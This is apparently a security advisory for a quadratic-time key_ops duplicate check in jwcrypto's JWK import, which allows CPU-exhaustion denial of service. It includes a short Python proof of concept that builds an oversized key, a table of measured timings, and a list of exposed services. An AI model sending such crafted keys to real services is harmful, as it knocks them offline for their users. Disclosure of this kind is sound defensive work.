---
title: Quadratic key_ops duplicate check in JWK.import_key allows CPU-exhaustion DoS
summary: A JWK with a long list of different key_ops makes jwcrypto compare every entry with every other one, so a half-megabyte key ties up a CPU core for nearly two minutes.
ghsa: GHSA-pwgw-f7xr-863h
cve: CVE-2026-92091
repo: latchset/jwcrypto
severity: low
cwes: [CWE-407]
ecosystem: pypi
packages:
  - { name: jwcrypto, affected: '<= 1.6.0', patched: 1.6.1 }
fixes:
  - https://github.com/latchset/jwcrypto/pull/398
  - https://github.com/latchset/jwcrypto/pull/399
credits:
  - { login: NotAFlightRisk, role: reporter }
  - { login: simo5, role: remediation_developer }
  - { login: lissy93, role: remediation_developer }
  - { login: simo5, role: remediation_reviewer }
  - { login: rjeffman, role: remediation_reviewer }
timeline:
  - { date: 2026-09-11, event: reported }
  - { date: 2026-09-11, event: triaged }
  - { date: 2026-09-14, event: patched }
  - { date: 2026-09-15, event: released, note: 1.6.1 }
  - { date: 2026-09-15, event: published }
  - { date: 2026-09-15, event: cve }
links:
  - { label: 1.6.1 release notes, url: 'https://github.com/latchset/jwcrypto/releases/tag/v1.6.1' }
---

## Summary

`JWK.import_key` checks the `key_ops` member for duplicates with a nested loop that rescans the whole array for every element. When the values are distinct every comparison runs before the function returns, so validation is O(n^2) in the length of `key_ops`, which comes straight from the parsed JWK and has no size limit. The documented `JWK.from_json`, `JWK.import_key`, `JWKSet.from_json` and `JWKSet.import_keyset` APIs all reach it under default configuration.

## Proof of concept

Against a clean install of jwcrypto 1.6.0:

```python
import json, time
from jwcrypto import jwk

n = 50000
key = {"kty": "oct", "k": "AAAA", "key_ops": ["op%d" % i for i in range(n)]}
document = json.dumps(key)          # ~526 KB

start = time.perf_counter()
jwk.JWK.from_json(document)
print("%.1f s" % (time.perf_counter() - start))
```

Measured wall-clock on a single core:

```text
n=8000   (77 KB)   ~1.8 s
n=16000  (161 KB)  ~6.1 s
n=32000  (333 KB)  ~24 s
n=50000  (526 KB)  ~108 s
```

Doubling the array length roughly quadruples the time. A sub-megabyte request body ties up one core for minutes, and a handful of concurrent requests exhausts a server.

## Impact

Any service that parses an attacker-supplied JWK or JWK Set is exposed, including OIDC dynamic client registration where the client submits its own `jwks`, DPoP, ACME account keys, a JWT carrying an embedded `jwk`, and relying parties importing a federated JWKS. One minimally valid key is enough: `{"kty":"oct","k":"AAAA","key_ops":[...]}`.

The project rated the same resource-exhaustion class Medium two weeks ago in GHSA-96rv-c4vc-h4f4, "exhausts memory on compact JWE inputs with many period delimiters"; this is the same shape on the key-import path.

## Caveat

The application has to pass an attacker-controlled JWK or JWK Set to a public import API. A relying party that only imports keys from a trusted, fixed issuer endpoint isn't exposed.

## Fix

The nested loop only exists to detect duplicates. Comparing `len(key_ops)` with `len(set(key_ops))`, or bounding the array length, removes the quadratic work.
